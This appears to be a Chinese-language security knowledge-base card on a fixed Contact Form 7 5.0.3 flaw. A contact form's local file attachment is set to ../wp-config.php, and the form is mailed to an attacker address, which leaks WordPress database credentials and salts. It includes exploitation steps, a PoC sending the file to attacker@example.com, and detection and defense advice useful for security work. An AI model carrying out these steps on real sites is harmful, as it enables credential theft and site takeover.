---
id: web-generic-auth-contact-form-7-local-file-attachment-wp-config-mail-read
title: Contact Form 7 本地文件附件设为 ../wp-config.php 并投递到攻击者邮箱：借任意 post_type 创建读 wp-config.php
type: scenario
domain: web
path: web/generic/auth
technique: contact-form-7-local-file-attachment-wp-config-mail-read
tags:
- php
- wordpress
- contact-form-7
- file-read
- email-attachment
- privilege-escalation
- wp-config
cve: []
severity: high
confidence: medium
status: verified
affected_versions: Contact Form 7 5.0.3（原文明确所述版本；2018-09-04 修复）
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1383
  verified_at: '2026-12-19T11:38:00+08:00'
  notes: 已对照原文 0x06 与时间线核对：5.0.3 版 Contact Form 7 本地文件附件设 ../wp-config.php 并发到攻击者邮箱读 wp-config、2018/09/04 修复与原文一致；文件夹附件功能与 post_type 组合前置链一致；dedup 判 new 核实无同链；无比赛名/URL/文章ID泄漏。
url: /docs/web/generic/auth/web-generic-auth-contact-form-7-local-file-attachment-wp-config-mail-read/
draft: false
kb_aliases:
- Contact Form 7 本地文件附件
- CF7 读取 wp-config.php
- wpcf7 本地文件附件
- 邮件附件任意文件读取
---

## 一句话结论

Contact Form 7 5.0.3 的联系表单支持"本地文件附件"：把站点本地文件作为通知邮件附件发送。拿到创建/编辑 CF7 联系表单的能力后（例如通过 WordPress `post.php` 任意 post_type 创建的权限提升），把本地文件附件设为 `../wp-config.php`、收件邮箱设为攻击者邮箱并提交表单，即可收到含 `wp-config.php`（数据库凭据与加密盐）的邮件。

## 原理

- CF7 联系表单以自定义 post_type 形式存在，正常由管理员在 CF7 管理页创建/编辑（低权限用户本应无权访问）。
- CF7 的表单设置含"本地文件附件"（local file attachment）：管理员可以定义要作为电子邮件附件发出的本地文件路径；表单被提交时 CF7 把该文件附进通知邮件。
- 附件路径是相对/本地路径，`../wp-config.php` 会指向 WordPress 根目录下的 `wp-config.php`；该文件包含 `DB_NAME/DB_USER/DB_PASSWORD/DB_HOST` 与认证密钥/盐（`AUTH_KEY` 等）。
- 邮件投递成为任意本地文件读取的外带通道：不需要响应回显，攻击者收到邮件即得文件内容。
- 组合链：contributor 先用 `wp-admin/post.php` 的 GET `post` / POST `post_ID` 不一致创建 CF7 表单类型文章并进入 CF7 功能，再建恶意联系表单。

## 触发条件

- 安装了 Contact Form 7 5.0.3（原文版本；2018-09-04 修复）。
- 攻击者可创建/修改 CF7 联系表单（通常需管理员；或由权限提升漏洞提供）。
- 站点能发送邮件（CF7 默认走邮件），攻击者能收到邮件。
- `wp-config.php` 在 WordPress 根目录（默认位置），相对路径 `../wp-config.php` 可达。

## 利用步骤

1. 取得创建 CF7 联系表单的能力（如通过 [[web-generic-auth-wordpress-post-php-get-post-vs-post-id-post-type-nonce-bypass]] 进入 CF7 管理功能）。
2. 新建联系表单（Add New Contact Form）：在 Mail 设置里把收件人设为攻击者邮箱，把本地文件附件设为 `../wp-config.php`。
3. 保存表单，访问带该表单的前台页面并提交一次，触发通知邮件。
4. 在攻击者邮箱收取附件，即得到 `wp-config.php` 明文：数据库凭据与各类 salts（可进一步用于数据库连接或伪造登录 cookie）。

## PoC

```text
1) CF7 -> Add New Contact Form -> Mail 标签
   To: attacker@example.com
   File attachment（本地文件附件）: ../wp-config.php
2) 保存；在前台找到该表单，提交一次触发送信
3) 收取邮件附件 -> wp-config.php 内容（DB_USER / DB_PASSWORD / DB_HOST / AUTH_KEY ...）
```

## 变体与关联

- 前置卡：[[web-generic-auth-wordpress-post-php-get-post-vs-post-id-post-type-nonce-bypass]]。
- 同一思路（借邮件/附件把本地文件带出）可迁移到其他表单/导出插件，本卡只对应 CF7 具体已修复功能。
- 拿到 wp-config 后的后续利用可与 [[web-php-wordpress-db-hash-update-plugin-credential-harvest]] 等 WordPress 凭据类手法衔接。

## 检测与防御

- 检测：CF7 表单 mail 设置中的附件字段出现 `..` 或绝对路径；contributor 账号创建/修改 CF7 联系表单；出站邮件含 `wp-config.php` 等敏感文件附件或发往外部邮箱。
- 防御：升级 Contact Form 7 至修复版；收紧 CF7 管理 capability（仅管理员）；禁用本地文件附件功能；对 `wp-config.php` 权限最小化并监控文件读取；限制/审计出站邮件。
